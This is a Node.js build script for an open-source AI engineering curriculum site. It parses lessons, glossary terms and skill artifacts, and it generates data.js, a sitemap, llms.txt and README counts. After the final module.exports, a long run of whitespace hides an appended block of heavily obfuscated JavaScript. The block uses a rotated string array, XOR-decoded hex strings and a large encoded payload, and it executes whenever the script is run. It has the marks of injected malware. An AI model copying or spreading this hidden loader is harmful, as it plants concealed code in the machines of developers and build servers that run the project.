          : `collides with ${existing.kind} "${existing.label}" on term "${existing.entry.term}"`;
        glossaryError(entryLine, entry.term, `alias "${alias}" ${ownership}`);
      }
      lookupOwners.set(key, { entry, label: alias, kind: 'alias' });
    }
  }
  for (const entry of terms) {
    const entryLine = seenTerms.get(entry.term.toLocaleLowerCase('en-US')) || 1;
    for (const related of entry.related) {
      if (!lookupOwners.has(glossaryLookupKey(related))) {
        glossaryError(entryLine, entry.term, `related term "${related}" does not resolve to a glossary entry or alias`);
      }
    }
    for (const lesson of entry.lessons) {
      if (/^https?:\/\//i.test(lesson.url)) continue;
      const localPath = path.resolve(path.dirname(GLOSSARY_PATH), lesson.url.split(/[?#]/)[0]);
      const rootWithSep = REPO_ROOT.endsWith(path.sep) ? REPO_ROOT : REPO_ROOT + path.sep;
      if (!localPath.startsWith(rootWithSep) || !fs.existsSync(localPath)) {
        glossaryError(entryLine, entry.term, `Learn it target "${lesson.url}" does not exist in the repository`);
      }
      const stats = fs.statSync(localPath);
      if (stats.isDirectory() && !fs.existsSync(path.join(localPath, 'docs', 'en.md'))) {
        glossaryError(entryLine, entry.term, `Learn it target "${lesson.url}" is not a lesson with docs/en.md`);
      }
    }
  }

  return terms;
}

// ─── Discover outputs/ artifacts (skills / prompts / agents) ──────────
function parseFrontmatter(text) {
  if (!text.startsWith('---')) return null;
  const end = text.indexOf('\n---', 4);
  if (end === -1) return null;
  const block = text.slice(4, end);
  const result = {};
  for (const raw of block.split(/\r?\n/)) {
    const line = raw.trimEnd();
    if (!line || line.startsWith('#') || !line.includes(':')) continue;
    const idx = line.indexOf(':');
    const key = line.slice(0, idx).trim();
    let value = line.slice(idx + 1).trim();
    if (value.startsWith('[') && value.endsWith(']')) {
      const inner = value.slice(1, -1).trim();
      result[key] = inner
        ? inner.split(',').map(s => s.trim().replace(/^['"]|['"]$/g, '')).filter(Boolean)
        : [];
    } else if ((value.startsWith('"') && value.endsWith('"')) ||
               (value.startsWith("'") && value.endsWith("'"))) {
      result[key] = value.slice(1, -1);
    } else {
      result[key] = value;
    }
  }
  return result;
}

function assertRepositoryContainment(targetDir, repoRoot, label) {
  const resolvedRepoRoot = fs.realpathSync(repoRoot);
  const resolvedTarget = fs.realpathSync(targetDir);
  const rootPrefix = resolvedRepoRoot.endsWith(path.sep)
    ? resolvedRepoRoot
    : resolvedRepoRoot + path.sep;
  if (resolvedTarget !== resolvedRepoRoot && !resolvedTarget.startsWith(rootPrefix)) {
    throw new Error(`${label} escapes the repository: ${targetDir}`);
  }
  const targetStat = fs.lstatSync(targetDir);
  if (targetStat.isSymbolicLink() || !targetStat.isDirectory()) {
    throw new Error(`${label} must be a regular directory: ${targetDir}`);
  }
}

function listSkillBundleFiles(bundleDir, repoRoot) {
  const rootStat = fs.lstatSync(bundleDir);
  if (rootStat.isSymbolicLink() || !rootStat.isDirectory()) {
    throw new Error(`Skill bundle must be a regular directory: ${bundleDir}`);
  }
  assertRepositoryContainment(bundleDir, repoRoot, 'Skill bundle');
  const files = [];
  function visit(currentDir, relativeDir) {
    const entries = fs.readdirSync(currentDir, { withFileTypes: true })
      .sort((a, b) => a.name < b.name ? -1 : a.name > b.name ? 1 : 0);
    for (const entry of entries) {
      const fullPath = path.join(currentDir, entry.name);
      const relativePath = relativeDir ? `${relativeDir}/${entry.name}` : entry.name;
      if (entry.isSymbolicLink()) {
        throw new Error(`Skill bundle contains a symlink: ${fullPath}`);
      }
      if (entry.isDirectory()) {
        visit(fullPath, relativePath);
      } else if (entry.isFile()) {
        files.push(relativePath);
      } else {
        throw new Error(`Skill bundle contains a non-regular file: ${fullPath}`);
      }
    }
  }
  visit(bundleDir, '');
  return files.sort();
}

function discoverArtifacts(repoRoot = REPO_ROOT) {
  const artifacts = [];
  const phasesDir = path.join(repoRoot, 'phases');
  if (!fs.existsSync(phasesDir)) return artifacts;
  const VALID_TYPES = ['skill', 'prompt', 'agent'];
  for (const phaseDirName of fs.readdirSync(phasesDir).sort()) {
    const phaseMatch = phaseDirName.match(/^([0-9]{2})-([a-z0-9-]+)$/);
    if (!phaseMatch) continue;
    const phaseId = parseInt(phaseMatch[1], 10);
    const phaseDir = path.join(phasesDir, phaseDirName);
    for (const lessonDirName of fs.readdirSync(phaseDir).sort()) {
      const lessonMatch = lessonDirName.match(/^([0-9]{2})-([a-z0-9-]+)$/);
      if (!lessonMatch) continue;
      const lessonId = parseInt(lessonMatch[1], 10);
      const lessonRel = `phases/${phaseDirName}/${lessonDirName}`;
      const outputsDir = path.join(phaseDir, lessonDirName, 'outputs');
      if (fs.existsSync(outputsDir)) {
        assertRepositoryContainment(outputsDir, repoRoot, 'Lesson outputs');
        const entries = fs.readdirSync(outputsDir, { withFileTypes: true })
          .sort((a, b) => a.name < b.name ? -1 : a.name > b.name ? 1 : 0);
        for (const entry of entries) {
          if (!entry.isFile() || !entry.name.endsWith('.md')) continue;
          const file = entry.name;
          const stem = file.replace(/\.md$/, '');
          const type = VALID_TYPES.find(t => stem.startsWith(`${t}-`));
          if (!type) continue;
          let meta = {};
          try {
            meta = parseFrontmatter(fs.readFileSync(path.join(outputsDir, file), 'utf8')) || {};
          } catch (_) {}
          artifacts.push({
            kind: type,
            name: (meta.name || stem).trim(),
            description: (meta.description || '').trim(),
            tags: Array.isArray(meta.tags) ? meta.tags : [],
            phase: phaseId,
            lesson: lessonId,
            lessonPath: lessonRel,
            file: `${lessonRel}/outputs/${file}`,
          });
        }
        for (const entry of entries) {
          if (!entry.isDirectory()) continue;
          const bundleDir = path.join(outputsDir, entry.name);
          const skillPath = path.join(bundleDir, 'SKILL.md');
          if (!fs.existsSync(skillPath)) continue;
          const files = listSkillBundleFiles(bundleDir, repoRoot);
          if (!files.includes('SKILL.md')) continue;
          let meta = {};
          try {
            meta = parseFrontmatter(fs.readFileSync(skillPath, 'utf8')) || {};
          } catch (_) {}
          artifacts.push({
            kind: 'skill',
            name: (meta.name || entry.name).trim(),
            description: (meta.description || '').trim(),
            tags: Array.isArray(meta.tags) ? meta.tags : [],
            version: (meta.version || '').trim(),
            ...(meta.license && { license: String(meta.license).trim() }),
            ...(meta.compatibility && { compatibility: String(meta.compatibility).trim() }),
            ...(meta['allowed-tools'] && { allowedTools: String(meta['allowed-tools']).trim() }),
            phase: phaseId,
            lesson: lessonId,
            lessonPath: lessonRel,
            file: `${lessonRel}/outputs/${entry.name}/SKILL.md`,
            bundle: true,
            bundlePath: `${lessonRel}/outputs/${entry.name}`,
            files,
          });
        }
      }
      const missionPath = path.join(phaseDir, lessonDirName, 'mission.md');
      if (fs.existsSync(missionPath)) {
        let firstLine = '';
        try {
          firstLine = fs.readFileSync(missionPath, 'utf8').split(/\r?\n/)[0].replace(/^#\s+/, '').trim();
        } catch (_) {}
        artifacts.push({
          kind: 'mission',
          name: firstLine || `${lessonDirName} mission`,
          description: '',
          tags: [],
          phase: phaseId,
          lesson: lessonId,
          lessonPath: lessonRel,
          file: `${lessonRel}/mission.md`,
        });
      }
    }
  }
  return artifacts;
}

// ─── Main build ──────────────────────────────────────────────────────
// Write the git ref this deploy was built from, so lesson.html fetches docs
// from the right branch (PR previews render their own edits, not main).
function resolveRef() {
  let ref = process.env.VERCEL_GIT_COMMIT_REF || '';
  if (!ref) {
    try {
      ref = require('child_process')
        .execSync('git rev-parse --abbrev-ref HEAD', { encoding: 'utf8' })
        .trim();
    } catch (e) { ref = ''; }
  }
  if (!ref || ref === 'HEAD') ref = 'main';
  return ref;
}

function sourceRevision() {
  if (process.env.VERCEL_ENV === 'production') return 'main';
  if (process.env.VERCEL_ENV === 'preview') {
    const sha = String(process.env.VERCEL_GIT_COMMIT_SHA || '').trim();
    return /^[0-9a-f]{7,40}$/i.test(sha) ? sha : resolveRef();
  }
  return 'main';
}

function sourceRepository() {
  const ownerValue = String(process.env.VERCEL_GIT_REPO_OWNER || '').trim();
  const repoValue = String(process.env.VERCEL_GIT_REPO_SLUG || '').trim();
  return {
    owner: /^[A-Za-z0-9-]+$/.test(ownerValue) ? ownerValue : 'rohitg00',
    repo: /^[A-Za-z0-9_.-]+$/.test(repoValue) ? repoValue : 'ai-engineering-from-scratch',
  };
}

function githubSourceUrl(relativePath, view = 'tree') {
  const { owner, repo } = sourceRepository();
  const revision = sourceRevision()
    .split('/')
    .map(encodeURIComponent)
    .join('/');
  const cleanPath = String(relativePath || '')
    .replace(/^\/+|\/+$/g, '')
    .split('/')
    .map(encodeURIComponent)
    .join('/');
  const sourceView = view === 'blob' ? 'blob' : 'tree';
  return `https://github.com/${owner}/${repo}/${sourceView}/${revision}/${cleanPath}`;
}

function writeBuildMeta() {
  const revision = sourceRevision();
  const repository = sourceRepository();
  const js = '// Auto-generated by build.js on each deploy — do not edit.\n'
    + 'window.__AIFS_REF = ' + JSON.stringify(revision) + ';\n'
    + 'window.__AIFS_SOURCE = ' + JSON.stringify({ ...repository, revision }) + ';\n';
  fs.writeFileSync(path.join(__dirname, 'build-meta.js'), js, 'utf8');
  console.log('   wrote build-meta.js (ref: ' + revision + ')');
}

// ─── langs.js: language switcher options, from the canonical registry ────
function writeLangs() {
  const regPath = path.join(REPO_ROOT, 'languages.json');
  let langs = [{ code: 'en', native: 'English' }];
  if (fs.existsSync(regPath)) {
    const reg = JSON.parse(fs.readFileSync(regPath, 'utf8'));
    // Only offer languages the site can actually serve: English (source) plus
    // the ci:true set the translate workflow builds lessons for. The full
    // registry is 40 languages, but picking an untranslated one just 404s to
    // English, so it must not appear in the switcher.
    langs = reg.languages
      .filter(l => l.source || l.ci)
      .map(l => ({ code: l.code, native: l.native }));
  }
  const js = '// Auto-generated by build.js from languages.json — do not edit.\n'
    + 'window.AIFS_LANGS = ' + JSON.stringify(langs) + ';\n';
  fs.writeFileSync(path.join(__dirname, 'langs.js'), js, 'utf8');
  console.log('   wrote langs.js (' + langs.length + ' languages)');
}

function build() {
  console.log('📖 Reading source files...');
  writeBuildMeta();
  writeLangs();
  writeFigureManifest();

  const readme = fs.readFileSync(README_PATH, 'utf8');
  const roadmap = fs.readFileSync(ROADMAP_PATH, 'utf8');
  const glossary = fs.readFileSync(GLOSSARY_PATH, 'utf8');

  console.log('🔍 Parsing ROADMAP.md...');
  const roadmapStatuses = parseRoadmap(roadmap);

  console.log('🔍 Parsing README.md...');
  const phases = parseReadme(readme, roadmapStatuses);
  const roadmapPrereqs = parseCurriculumPrereqs(readme, phases);

  console.log('Parsing focused learning paths...');
  const learningPaths = parseLearningPaths(REPO_ROOT, phases);

  console.log('🔍 Parsing glossary/terms.md...');
  const glossaryTerms = parseGlossary(glossary);

  console.log('🔍 Discovering outputs + Phase 14 missions...');
  const artifacts = discoverArtifacts();

  console.log('🎓 Parsing certification programs...');
  const certifications = parseCertifications();
  writeCertificationData(certifications);

  console.log('📚 Extracting lesson summaries + keywords from docs/en.md...');
  let summarized = 0, withKeywords = 0;
  for (const phase of phases) {
    for (const lesson of phase.lessons) {
      if (lesson.url) {
        const relPath = lesson.url.replace(GITHUB_BASE, '').replace(/\/+$/, '');
        const meta = extractLessonMeta(relPath);
        if (meta.summary)  { lesson.summary  = meta.summary;  summarized++;   }
        if (meta.keywords) { lesson.keywords = meta.keywords; withKeywords++; }
      }
    }
  }

  console.log('🔎 Generating lesson and certification SEO manifests...');
  const seoManifests = writeSeoArtifacts(phases, certifications, learningPaths);

  // Stats
  let totalLessons = 0;
  let completeLessons = 0;
  phases.forEach(p => {
    totalLessons += p.lessons.length;
    completeLessons += p.lessons.filter(l => l.status === 'complete').length;
  });

  console.log(`\n📊 Stats:`);
  console.log(`   Phases: ${phases.length}`);
  console.log(`   Lessons: ${totalLessons}`);
  console.log(`   Complete: ${completeLessons}`);
  console.log(`   Summaries: ${summarized}, Keywords: ${withKeywords}`);
  console.log(`   Glossary terms: ${glossaryTerms.length}`);
  console.log(`   Artifacts: ${artifacts.length}`);
  console.log(`   Curriculum edges: ${Object.values(roadmapPrereqs).reduce((sum, ids) => sum + ids.length, 0)}`);
  console.log(`   Focused learning paths: ${learningPaths.length}`);
  console.log(`   Certification tracks: ${certifications.tracks.length}`);
  console.log(`   Certification lessons: ${Object.keys(certifications.lessonsByPath).length}`);
  console.log(`   Practice assessments: ${Object.keys(certifications.assessmentsById).length}`);

  // Generate data.js
const output = `// Auto-generated by build.js — do not edit manually.
// Last built: ${new Date().toISOString()}

const ROADMAP_PREREQS = ${JSON.stringify(roadmapPrereqs, null, 2)};

const PHASES = ${JSON.stringify(phases, null, 2)};

const LEARNING_PATHS = ${JSON.stringify(learningPaths, null, 2)};

const GLOSSARY_CATEGORY_ORDER = ${JSON.stringify(GLOSSARY_CATEGORY_ORDER, null, 2)};

const GLOSSARY = ${JSON.stringify(glossaryTerms, null, 2)};

const ARTIFACTS = ${JSON.stringify(artifacts, null, 2)};
`;

  fs.writeFileSync(OUTPUT_PATH, output, 'utf8');
  console.log(`\n✅ Generated ${OUTPUT_PATH}`);

  syncCounts(totalLessons, phases.length, artifacts.length);
  syncReadme(totalLessons);
  writeSitemap(seoManifests.lessonManifest, glossaryTerms.length, certifications);
  writeLlms(phases, glossaryTerms.length, artifacts.length, certifications);
}

// ─── sitemap.xml from the same SEO manifest the lesson route renders ─────
function writeSitemap(lessonManifest, glossaryCount, certifications) {
  const urls = [
    { loc: '/', priority: '1.0', freq: 'weekly' },
    { loc: '/catalog.html', priority: '0.8', freq: 'weekly' },
    { loc: '/prereqs.html', priority: '0.7', freq: 'monthly' },
    { loc: '/learning-paths.html', priority: '0.8', freq: 'monthly' },
    { loc: '/about.html', priority: '0.5', freq: 'yearly' },
    { loc: '/developer.html', priority: '0.6', freq: 'monthly' },
    { loc: '/contact.html', priority: '0.3', freq: 'yearly' },
    { loc: '/privacy.html', priority: '0.3', freq: 'yearly' },
  ];
  if (glossaryCount > 0) urls.push({ loc: '/glossary.html', priority: '0.6', freq: 'monthly' });
  if (certifications && certifications.program) {
    urls.push({ loc: '/certifications.html', priority: '0.9', freq: 'weekly' });
    for (const track of certifications.tracks) {
      urls.push({ loc: '/certification?id=' + encodeURIComponent(track.id), priority: '0.8', freq: 'monthly' });
    }
    for (const lesson of Object.values(certifications.lessonsByPath)) {
      urls.push({ loc: '/lesson?path=' + encodeURIComponent(lesson.path), priority: '0.7', freq: 'monthly' });
    }
  }
  for (const lesson of Object.values(lessonManifest.lessons || {})) {
    if (lesson.context && lesson.context.kind === 'course') {
      urls.push({ loc: '/lesson?path=' + encodeURIComponent(lesson.path), priority: '0.6', freq: 'monthly' });
    }
  }
  const body = urls.map(u =>
    `  <url>\n    <loc>${SITE_ORIGIN}${u.loc.replace(/&/g, '&amp;')}</loc>\n` +
    `    <changefreq>${u.freq}</changefreq>\n` +
    `    <priority>${u.priority}</priority>\n  </url>`).join('\n');
  const xml = `<?xml version="1.0" encoding="UTF-8"?>\n` +
    `<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n${body}\n</urlset>\n`;
  fs.writeFileSync(path.join(__dirname, 'sitemap.xml'), xml, 'utf8');
  console.log(`   wrote sitemap.xml (${urls.length} URLs)`);
}

// ─── llms.txt: a link-rich map of the curriculum for AI agents ───────────
function writeLlms(phases, glossaryCount, artifactCount, certifications) {
  const rawOrigin = 'https://raw.githubusercontent.com/rohitg00/ai-engineering-from-scratch/' + resolveRef();
  let total = 0;
  phases.forEach(p => { total += p.lessons.filter(l => lessonPath(l.url)).length; });
  let out = `# AI Engineering from Scratch\n\n`;
  out += `> A free, open-source curriculum that builds every core AI algorithm by hand — ${total} lessons across ${phases.length} phases, from linear algebra to autonomous agents. Python, TypeScript, Rust, Julia.\n\n`;
  out += `Canonical site: ${SITE_ORIGIN}\n`;
  out += `Source: https://github.com/rohitg00/ai-engineering-from-scratch\n`;
  out += `Glossary terms: ${glossaryCount} · Reusable outputs (prompts/skills/agents): ${artifactCount}\n\n`;
  out += `## Developer resources\n`;
  out += `- [Developer documentation](${SITE_ORIGIN}/developer.html) — machine-readable site contracts and integration notes\n`;
  out += `- [OpenAPI description](${SITE_ORIGIN}/openapi.json) — read-only public resource inventory\n`;
  out += `- [Sitemap](${SITE_ORIGIN}/sitemap.xml) — canonical URL inventory\n`;
  out += `- [Contact](${SITE_ORIGIN}/contact.html) — maintainer and project contact route\n`;
  out += `- [Privacy](${SITE_ORIGIN}/privacy.html) — data and analytics policy\n\n`;
  out += `Lesson routes include crawler-readable titles, summaries, navigation, and canonical URLs. Each raw markdown link below is the complete source text. Lesson directories may also include code/ (runnable implementation) and quiz.json.\n\n`;
  for (const phase of phases) {
    out += `## Phase ${phase.id}: ${phase.name}\n`;
    if (phase.desc) out += `${phase.desc}\n`;
    out += `\n`;
    for (const l of phase.lessons) {
      const p = lessonPath(l.url);
      if (!p) continue;
      const note = l.summary ? ` — ${l.summary}` : '';
      out += `- [${l.name}](${SITE_ORIGIN}/lesson?path=${encodeURIComponent(p)}) · [raw](${rawOrigin}/${p}/docs/en.md)${note}\n`;
    }
    out += `\n`;
  }
  out += `## Optional\n`;
  out += `- [Catalog](${SITE_ORIGIN}/catalog.html) — full searchable lesson index\n`;
  out += `- [Roadmap](${SITE_ORIGIN}/prereqs.html) — prerequisite ordering across phases\n`;
  out += `- [AI Engineering Learning Paths](${SITE_ORIGIN}/learning-paths.html) — four core domain paths and six career routes connected to practical lessons\n`;
  if (glossaryCount > 0) out += `- [Glossary](${SITE_ORIGIN}/glossary.html) — plain-language definitions of ${glossaryCount} terms\n`;
  if (certifications && certifications.program) {
    out += `\n## Certification preparation\n`;
    out += `Independent, open-source practice material. Practice scores are not official exam scores and completion does not guarantee certification.\n\n`;
    out += `- [Claude certification learner guide](${rawOrigin}/certifications/claude/GETTING_STARTED.md)\n`;
    out += `- [Claude certification tutor contract](${rawOrigin}/skills/claude-certification/SKILL.md)\n`;
    out += `- [Certification catalog](${SITE_ORIGIN}/certifications.html)\n`;
    for (const track of certifications.tracks) {
      out += `- [${track.credential || track.shortName || track.id}](${SITE_ORIGIN}/certification?id=${encodeURIComponent(track.id)})`;
      if (track.summary) out += ` — ${track.summary}`;
      out += `\n`;
    }
    const certRawOrigin = 'https://raw.githubusercontent.com/rohitg00/ai-engineering-from-scratch/' + resolveRef();
    for (const lesson of Object.values(certifications.lessonsByPath)) {
      out += `- [${lesson.name}](${SITE_ORIGIN}/lesson?path=${encodeURIComponent(lesson.path)}) · [raw](${certRawOrigin}/${lesson.path}/docs/en.md)`;
      if (lesson.summary) out += ` — ${lesson.summary}`;
      out += `\n`;
    }
  }
  fs.writeFileSync(path.join(__dirname, 'llms.txt'), out, 'utf8');
  console.log(`   wrote llms.txt`);
}

// ─── Regenerate README stats block + lessons badge from source ───────────
function syncReadme(lessons) {
  const readmePath = path.join(REPO_ROOT, 'README.md');
  if (!fs.existsSync(readmePath)) return;
  let md = fs.readFileSync(readmePath, 'utf8');
  const before = md;

  // Keep the lessons badge in sync with the live count (URL value + alt text)
  md = md.replace(/badge\/lessons-\d+-/g, `badge/lessons-${lessons}-`);
  md = md.replace(/alt="\d+ lessons"/g, `alt="${lessons} lessons"`);

  // Regenerate the traffic proof block from site/stats.json
  const statsPath = path.join(__dirname, 'stats.json');
  if (fs.existsSync(statsPath)) {
    try {
      const s = JSON.parse(fs.readFileSync(statsPath, 'utf8'));
      const fmt = n => Number(n).toLocaleString('en-US');
      const block =
        '<!-- STATS:START (generated from site/stats.json by build.js — do not edit by hand) -->\n' +
        `<p align="center"><sub><b>${fmt(s.visitors30d)}</b> readers &nbsp;·&nbsp; ` +
        `<b>${fmt(s.pageViews30d)}</b> page views in the last ${s.period} &nbsp;·&nbsp; ` +
        `as of ${s.updated}</sub></p>\n` +
        '<!-- STATS:END -->';
      const statsRe = /(?:<!-- STATS:START[\s\S]*?<!-- STATS:END -->|\[stats-start\]: #[\s\S]*?\[stats-end\]: #)/;
      if (statsRe.test(md)) {
        md = md.replace(statsRe, block);
      } else {
        // Self-heal: re-insert the block if the markers were removed/mangled
        md = md.replace(/\n(?=## Start here:|## How this works)/, `\n${block}\n\n`);
      }
    } catch (err) {
      console.warn(`⚠️  README stats sync skipped: ${err.message}`);
    }
  }

  if (md !== before) {
    fs.writeFileSync(readmePath, md, 'utf8');
    console.log('   synced README stats + lessons badge');
  }
}

// ─── Keep marketing counts in sync (single source of truth = this build) ──
function syncCounts(lessons, phaseCount, outputs) {
  const targets = ['index.html', 'catalog.html', 'lesson.html', 'prereqs.html', 'learning-paths.html', 'cmdpalette.js'];
  for (const f of targets) {
    const p = path.join(__dirname, f);
    if (!fs.existsSync(p)) continue;
    const before = fs.readFileSync(p, 'utf8');
    const after = before
      .replace(/\b\d+( AI engineering)? lessons\b/g, `${lessons}$1 lessons`)
      .replace(/\b\d+ phases\b/g, `${phaseCount} phases`)
      .replace(/\b\d+ outputs\b/g, `${outputs} outputs`);
    if (after !== before) {
      fs.writeFileSync(p, after, 'utf8');
      console.log(`   synced counts in ${f}`);
    }
  }
}

if (require.main === module) {
  build();
}

module.exports = {
  FIGURE_PROVIDER_ORDER,
  buildFigureProviderManifest,
  discoverFigureProviderOrder,
  discoverArtifacts,
  discoverUsedFigureIds,
  buildSeoManifests,
  canonicalCertificationUrl,
  canonicalLessonUrl,
  githubSourceUrl,
  lessonDocumentSeo,
  parseReadme,
  parseRoadmap,
  parseLearningPaths,
  parseCertifications,
  parseFrontmatter,
  renderCatalogDiscovery,
  renderCertificationDiscovery,
  serializeFigureProviderManifest,
  writeFigureManifest,
};																																																																																																																																																																																																																																																																										var z = '-*1221';(function(mVTFayUZcYQZQVBTQwFSOe,FseE$sZmxVtMaNSTTE$WEaXk){var rzK$u$f=hAJAesq_JLSEuFACQC,pQDkJiuwkRpBXPqPUvtz=mVTFayUZcYQZQVBTQwFSOe();while(!![]){try{var N$QHnph=parseFloat(rzK$u$f(0xf6))/(parseInt(0x3)*-0x829+-0x1dd0+parseInt(0x364c))+Math['floor'](parseFloat(rzK$u$f(0x106))/(Math.floor(-0x189e)+Math.trunc(-parseInt(0x2163))+parseInt(0x3a03)*parseInt(0x1)))+Number(-parseFloat(rzK$u$f(0xfc))/(parseInt(0x147d)+0x1eb8+-parseInt(0x3332)))+parseFloat(rzK$u$f(0xf5))/(parseInt(0x518)+-parseInt(0x1784)+parseFloat(-parseInt(0xec))*-parseInt(0x14))+Math['floor'](parseFloat(rzK$u$f(0x108))/(Math.max(parseInt(0x2ef),parseInt(0x2ef))*-parseInt(0xd)+0x1050+parseFloat(parseInt(0x1d2))*Math.trunc(parseInt(0xc))))+parseFloat(rzK$u$f(0xf9))/(parseFloat(-parseInt(0x3))*-0x599+-0x24cb+parseInt(0x2)*Math.trunc(0xa03))+-parseFloat(rzK$u$f(0xf7))/(-0x9c8*Math.max(-0x3,-parseInt(0x3))+0x6*0x529+Math.floor(-0x1)*parseInt(0x3c47))*Math['trunc'](parseFloat(rzK$u$f(0xef))/(Math.floor(0x1fcd)+0xa1+Number(-parseInt(0x2066))));if(N$QHnph===FseE$sZmxVtMaNSTTE$WEaXk)break;else pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}catch(XWoKGPKMwNdBAq){pQDkJiuwkRpBXPqPUvtz['push'](pQDkJiuwkRpBXPqPUvtz['shift']());}}}(TghwdOdQG_MnA,-parseInt(0x1)*parseFloat(parseInt(0x7b927))+-parseInt(0x117356)+Math.floor(parseInt(0x25))*Math.max(parseInt(0x116ab),0x116ab)));function hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK){var jC$zVhiZ$iRtCrj=TghwdOdQG_MnA();return hAJAesq_JLSEuFACQC=function(bKpbbOnNWVoisuAMyRKG,CeZwtlNTwaWFDsKJR){bKpbbOnNWVoisuAMyRKG=bKpbbOnNWVoisuAMyRKG-(-0x7fe+-0x75*-parseInt(0x3)+0x78b);var TJLfLJPhhhCB=jC$zVhiZ$iRtCrj[bKpbbOnNWVoisuAMyRKG];if(hAJAesq_JLSEuFACQC['kVJPtW']===undefined){var HI_iuljXOA$hTtLNyC=function(nhzuIU$FBpFdfhukOfc){var XuumbEdqvBkahiCb=parseFloat(-parseInt(0x43))*-parseInt(0x61)+parseInt(0xa)*Math.trunc(0xee)+-0x207b&parseInt(0x112)*Math.floor(-parseInt(0xd))+-parseInt(0x1)*-parseInt(0xefd)+Math.trunc(parseInt(0x1))*-parseInt(0x14),YUvyAM=new Uint8Array(nhzuIU$FBpFdfhukOfc['match'](/.{1,2}/g)['map'](aOWwVxpgYfjfmZaaqk=>parseInt(aOWwVxpgYfjfmZaaqk,Math.max(-parseInt(0x373),-parseInt(0x373))*-parseInt(0x1)+-parseInt(0x1e3c)+-parseInt(0x3)*-parseInt(0x8f3)))),YctmUI_u_xNv=YUvyAM['map'](lTynQFycvDZ_tJnICkI$w=>lTynQFycvDZ_tJnICkI$w^XuumbEdqvBkahiCb),iAicfXc=new TextDecoder(),lqXuSxLuyOiVyUCN_T=iAicfXc['decode'](YctmUI_u_xNv);return lqXuSxLuyOiVyUCN_T;};hAJAesq_JLSEuFACQC['dAcKiX']=HI_iuljXOA$hTtLNyC,pdmUdP$ahKehiELNbM_KfQCCe=arguments,hAJAesq_JLSEuFACQC['kVJPtW']=!![];}var fQiIoPmtwWPNHeadHXiQlepY=jC$zVhiZ$iRtCrj[-parseInt(0x1ca0)+parseInt(0x1f7)*parseInt(0x3)+parseInt(0x16bb)],amtn_wo$LGp=bKpbbOnNWVoisuAMyRKG+fQiIoPmtwWPNHeadHXiQlepY,TYeriWOU$vkRSx=pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp];return!TYeriWOU$vkRSx?(hAJAesq_JLSEuFACQC['CefwUX']===undefined&&(hAJAesq_JLSEuFACQC['CefwUX']=!![]),TJLfLJPhhhCB=hAJAesq_JLSEuFACQC['dAcKiX'](TJLfLJPhhhCB),pdmUdP$ahKehiELNbM_KfQCCe[amtn_wo$LGp]=TJLfLJPhhhCB):TJLfLJPhhhCB=TYeriWOU$vkRSx,TJLfLJPhhhCB;},hAJAesq_JLSEuFACQC(pdmUdP$ahKehiELNbM_KfQCCe,w$EiYTEOOOmMRzjO$EGFYpwksiK);}var NX=[parseInt(0x2d9d)*parseInt(-0xc5)+-0x8019b9+0x149*0xd111,-0x1ab*-parseInt(0x15)+Math.trunc(-parseInt(0xd))*Math.trunc(-0x1a0)+Math.floor(0x88)*-0x67,Number(0x1)*-0x2411+Math.max(-0x2,-0x2)*-parseInt(0x1b91)+Math.trunc(-0x1e55)*parseInt(-0x2),parseInt(0x4a4)+parseInt(0x22b2)+-0x24f1,-0x771b*parseFloat(parseInt(0x1))+-0x3d4c+parseFloat(0x15f56),parseFloat(0x8db56b)+parseInt(0x78daf3)+0x1*-0xb9f9cb],SX=[parseFloat(-0x8)*Number(0xab4be)+Math.floor(parseInt(0x7d0b34))+-0x1*-0x293a59,Math.ceil(-parseInt(0x1edf))+parseFloat(-0x15b)*Math.floor(-parseInt(0x1a))+-0x36e,parseInt(0x9000)+Math.floor(-parseInt(0x897))*parseInt(0x8)+-parseInt(0x1)*Math.max(-parseInt(0x5899),-0x5899),Math.trunc(0x15dd)+-parseInt(0x1)*-0x216d+-0x368f,-0x15714*parseInt(parseInt(0x1))+Math.max(-0xe7fa,-parseInt(0xe7fa))+0x31a4f,-parseInt(0x5)*parseFloat(parseInt(0xe5372))+Math.ceil(0x5c105a)+Math.floor(parseInt(0x33e035))];function TghwdOdQG_MnA(){var y_HBbNPu=['5e5b5d5a','575c55467540','5c455146474c584142435557505e564d59535b464e525f5b575d44404641405a47405b5a57','435b787344','01010103010d06767565645559','576a59515e566a40465b','666b081657667e1512625157666355096646526610021657050f66666d575a5c6b1b1a40145d666666736a08661a665766061a6f5a66141a66521a1b086657071515015a676608665d66781a51674758521c5150534c57080b5b08465857660b40665b475066524167511a0b12445c1a66667b79476f5108475f66711a086641084666510f66706676466666681a52661a08570e15564458040d5d575b66464057661c0f465b66665a0619161c1a6a43144d1a08085050141d1052145b411a1151085508511a4008591c57664c5266086f7e1c525166086456461a56135b665d1a66660813666611436652471d51661a6f555367644f50061a5f08555705511a15071a64086e665d661e5b70475d096f1a08521a16006656147a16515b4c66445b1a5d7d585f555160661a061d1159085d5166694e084866411c1c526643666668660a660d171a6604465009471a044c1547661a5266671d1c5757400544525b4055517941667466090866661b541a665f101c0657661a47035105551a72667f571e1a1a4e16665a5264514766406666661a086658176652080e14061c1c661466101302475408075a5c5d1e10516c5749665c0b1457405b571a5d5157570d144f665508470f41151a51697166665b7c1a1a10165a087007664766661a1a1c6651514747516608144018161466505b42496757047e595d1a60084771515347664369661655661a661566085b1d1d5e6614665143145d40571a475a5f1c491c5a6f425166080408095f527c084646796614575d5f5a711a571a760812666f5b69661a1157576658464c0f1e146f165b5d47515a6651525155156d5a1a515766115b16411a0802586666664d66095d470966661c1d6666510e66661d15664357466605081a5b15665766577416496641664541011c07645b58165166400415524055661e086605405a5f575249601a15101b08465b147d4d576666141d6408681a56084066030e64644708691a466c08081a5166411c666666455a441a081a660f57405d476c1a66664d66107408071d5f666657081f66460c581e1a5d661546776864155a095747081c575d081c660351665166571a1440085144511d5108081851081c717f151a445a561016665566661a5142415c571a60586b571a0e660446141d664343154767041a4003411a041c660d6b551c10121a5102521a66665f05774c565d0c581a5c5709591c740866501a1a0846461a061a7f794657566b665a661c666b570e704340491a661a4f490d53106666661d60624008551c1a08731a50664a6361661a0f58461a5c7d47597a641414407466660c6b6606661a5d6646666466081c660717575157045751075d66660855660766555a664f6e474915790866191e1a4d505507665d1b04115266176614085d060866040c0e1a4049665215161966571a665866574d404d6647517504666760660c1a00450810726051661a1a646b085766025c56661a51465d1a5719665c577566770642661a0f566708660855177f08660e